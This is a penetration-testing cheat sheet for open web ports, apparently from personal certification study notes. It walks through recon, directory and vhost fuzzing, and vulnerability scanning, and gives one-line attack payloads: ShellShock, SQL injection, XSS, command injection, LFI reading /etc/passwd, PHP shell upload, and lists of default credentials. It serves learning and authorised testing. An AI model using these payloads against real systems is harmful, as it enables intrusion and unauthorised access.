# 🌐 Port 80/443 — HTTP/HTTPS is Open

> Web services are usually your **biggest attack surface**. This is often where you'll find your way in.

---

## Step 1: Initial Recon
```bash
# What's the tech stack?
whatweb http://<TARGET>
curl -I http://<TARGET>
wappalyzer  # browser extension

# Check robots.txt and sitemap
curl http://<TARGET>/robots.txt
curl http://<TARGET>/sitemap.xml

# Check for SSL certificate info (domains, emails)
openssl s_client -connect <TARGET>:443 | openssl x509 -noout -text
```

## Step 2: Directory & File Fuzzing
```bash
# Gobuster
gobuster dir -u http://<TARGET> -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,html,txt,bak,old,asp,aspx,jsp

# Feroxbuster (recursive, fast)
feroxbuster -u http://<TARGET> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html

# ffuf
ffuf -u http://<TARGET>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -mc 200,301,302,403
```

## Step 3: Subdomain / Virtual Host Enumeration
```bash
# VHost fuzzing (same IP, different hostname)
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://<TARGET> -H "Host: FUZZ.<DOMAIN>" -fs <DEFAULT_SIZE>

gobuster vhost -u http://<TARGET> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain

# Add discovered vhosts to /etc/hosts
echo "<TARGET_IP> sub.<DOMAIN>" | sudo tee -a /etc/hosts
```

## Step 4: Vulnerability Scanning
```bash
nikto -h http://<TARGET>
nmap --script http-vuln* -p80,443 <TARGET>
```

## Step 5: Identify Technology → Attack!

| Technology | How to Identify | What to Do |
|------------|----------------|------------|
| WordPress | `/wp-login.php`, `wp-content/` in source | `wpscan --url http://<TARGET> --enumerate ap,at,u` |
| Joomla | `/administrator/` | `joomscan -u http://<TARGET>` |
| Drupal | `/node/1`, `CHANGELOG.txt` | `droopescan scan drupal -u http://<TARGET>` |
| Tomcat | `/manager/html` | Default creds: `tomcat:tomcat`, `admin:admin` |
| Jenkins | `/login`, `/script` | Groovy script console = RCE |
| IIS | `Server: Microsoft-IIS` header | Check for short name scanning, WebDAV |
| CGI | `/cgi-bin/` | ShellShock: `curl -A '() { :; }; echo; /bin/id' http://<TARGET>/cgi-bin/script.sh` |

## Step 6: Web Attack Checklist

Try these on every form, parameter, and input:

| Attack | Test | Full Notes |
|--------|------|------------|
| SQL Injection | `' OR 1=1-- -` in login/search | [[SQLi|Pentest-Notes-Web-Applications-Web-Attacks-Sql-Injection]] |
| XSS | `<script>alert(1)</script>` | [[XSS|Pentest-Notes-Web-Applications-Web-Attacks-Cross-Site-Scripting-Xss]] |
| Command Injection | `; whoami`, `| id`, `` `id` `` | [[Command Injection|Pentest-Notes-Web-Applications-Web-Attacks-Os-Command-Injection]] |
| LFI | `../../../../etc/passwd` in `file=`, `page=` params | [[LFI|Pentest-Notes-Web-Applications-Web-Attacks-Local-File-Inclusion-Lfi]] |
| File Upload | Upload `.php`, `.phtml`, `.php5` shell | [[File Upload|Pentest-Notes-Web-Applications-Web-Attacks-File-Uploads]] |
| XXE | XML entity injection in upload/API | [[XXE|Pentest-Notes-Web-Applications-Web-Attacks-Xml-External-Entities-Xxe]] |
| IDOR | Change `id=1` to `id=2` | [[IDOR|Pentest-Notes-Web-Applications-Web-Attacks-Insecure-Direct-Object-References-Idor]] |
| SSRF | Internal URLs in fetch/proxy params | [[Server-side Attacks|My-Certifications-Cpts-Notes-Server-Side-Attacks]] |

## Step 7: Default Credentials
Always try defaults on login pages:
```
admin:admin
admin:password
root:root
admin:admin123
guest:guest
```
> 📖 [[Default Passwords|Resources-Cheat-Sheets-Default-Passwords]]

> 📖 **Detailed notes:** [[Web Applications|Pentest-Notes-Web-Applications]] · [[Web Attacks|Pentest-Notes-Web-Applications-Web-Attacks]] · [[Fuzzing|Pentest-Notes-Web-Applications-Fuzzing]] · [[Web Technologies|Pentest-Notes-Web-Applications-Web-Technologies]]
